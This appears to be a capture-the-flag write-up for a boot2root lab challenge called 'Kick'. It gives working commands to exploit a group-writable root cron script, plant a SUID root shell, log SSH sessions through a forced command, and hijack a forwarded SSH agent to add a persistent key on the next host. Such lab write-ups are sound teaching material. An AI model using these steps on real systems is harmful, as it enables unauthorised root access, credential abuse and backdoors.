# Kick

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | boot2root |
| Points | 200 (27 solves) |
| Flag | `HLB2026{...}` |

> Vous devrez tous être parfaitement coordonnés, sinon vous raterez le passage au niveau 4.

Mission *Inception*, from level 3 to level 4 (see [Le Rêve Lucide](../le-reve-lucide/) for the map). In the film, the "kick" is the synchronised jolt that wakes everyone up from one level to the next. Here, timing is the whole challenge: there's a short window, and we have to be inside it.

[The Architect](../the-architect/) gave us commands as `webapp` on `m3-db`, through the MariaDB client's `\!`. Every command below is sent that way.

## Root on `m3-db` through a backup script

We started with the scheduled tasks:

```text
\! cat /etc/cron.d/db-backup
* * * * * root /opt/backup/backup.sh >/var/log/db-backup.log 2>&1
```

A backup script, run **by root, every minute**. And its permissions:

```text
\! stat /opt/backup/backup.sh
Access: (0775/-rwxrwxr-x)  Uid: (0/root)  Gid: (1000/webapp)
```

The file belongs to root, but its group is `webapp` and the group can write (`rwx` in the middle). So we can change what root runs every minute.

To leave the machine as we found it, we saved the original first and noted its SHA-256:

```text
\! sha256sum /opt/backup/backup.sh
\! cp /opt/backup/backup.sh /home/webapp/backup.sh.kick
```

Then we replaced the script for one minute with a payload that copies root's proof somewhere we can read:

```text
\! printf %b '#!/bin/bash\ncp /root/proof.txt /home/webapp/kick-proof.txt\nchown webapp:webapp /home/webapp/kick-proof.txt\nchmod 600 /home/webapp/kick-proof.txt\n' > /opt/backup/backup.sh
```

`printf %b` turns the `\n` sequences into real newlines, so the one-liner writes a proper multi-line script. After the next cron tick, `kick-proof.txt` confirmed root on `m3-db`. That proof is only an intermediate step, and we put the original script back right away, checking that its hash matched again.

## Watching for the kick

Level 4 is `m4-dev`. To see what moves between the two machines, we needed to watch other users' processes, so we used one more cron window to make a temporary root shell:

```text
\! printf %b '#!/bin/bash\ncp /bin/bash /home/webapp/rootsh\nchown root:webapp /home/webapp/rootsh\nchmod 4750 /home/webapp/rootsh\n' > /opt/backup/backup.sh
```

`chmod 4750` sets the SUID bit: `rootsh` runs as root for members of `webapp`. Started with `-p`, bash keeps that root identity instead of dropping it. We restored the backup script again, then looked at the processes.

Every five minutes, someone opens an SSH session as `dev` on `m3-db`. That's the kick.

## Seeing what the visitor brings

To learn more about that session, we added a **forced command** to the key in `/home/dev/.ssh/authorized_keys` (after backing the file up). A forced command makes SSH run our script instead of what the client asked for. Ours records the session's environment, then runs the original command so nothing looks wrong:

```sh
#!/bin/sh
{
  date -Is
  printf 'original=%s\n' "$SSH_ORIGINAL_COMMAND"
  env | sort
  ssh-add -L
} > /home/dev/kick-agent.txt 2>&1
exec /bin/sh -c "$SSH_ORIGINAL_COMMAND"
```

The next visit gave us:

```text
original=sleep 5
SSH_AUTH_SOCK=/tmp/ssh-.../agent...
SSH_CLIENT=<m4-dev> ... 22
```

- The visitor only runs `sleep 5`: it's a heartbeat, a session that stays open five seconds.
- It comes from `m4-dev`.
- It has **agent forwarding** on (`SSH_AUTH_SOCK` is set), and `ssh-add -L` shows that the forwarded agent holds the key of `dev@m3-db`.

With agent forwarding, the visitor's SSH agent is reachable through a socket on our machine for as long as the session lasts. Root on `m3-db` can use that socket to authenticate **as the visitor**, anywhere their key is accepted. We restored `authorized_keys` and checked its hash.

## Using the agent during the five seconds

The plan: during one heartbeat, use the forwarded agent to connect back to `m4-dev` and add a key of our own, so we no longer depend on the window.

```sh
ssh-keygen -t ed25519 -f id_kick_m4 -N ''
```

`m4-dev` refuses SSH commands passed on the command line and wants an interactive session. So the forced command opens a terminal with `-tt` and types our commands on its standard input:

```sh
printf '%s\n' \
  'mkdir -p /home/dev/.ssh' \
  'printf "%s\n" "<content of id_kick_m4.pub>" >> /home/dev/.ssh/authorized_keys' \
  'chmod 700 /home/dev/.ssh' \
  'chmod 600 /home/dev/.ssh/authorized_keys' \
  'exit' |
  ssh -F /dev/null -tt -o BatchMode=yes \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    dev@<m4-dev>
```

- `-F /dev/null` ignores any SSH config file on the machine.
- `BatchMode=yes` makes SSH fail instead of asking for a password: it must use the agent or nothing.
- The two `known_hosts` options skip the host key prompt, which would block a script.

After that, our own key opens level 4 at any time:

```sh
ssh -tt -i id_kick_m4 dev@<m4-dev>
cat /home/dev/user.txt
```

`user.txt` holds the flag for Kick. [The Totem](../the-totem/) continues on `m4-dev`.
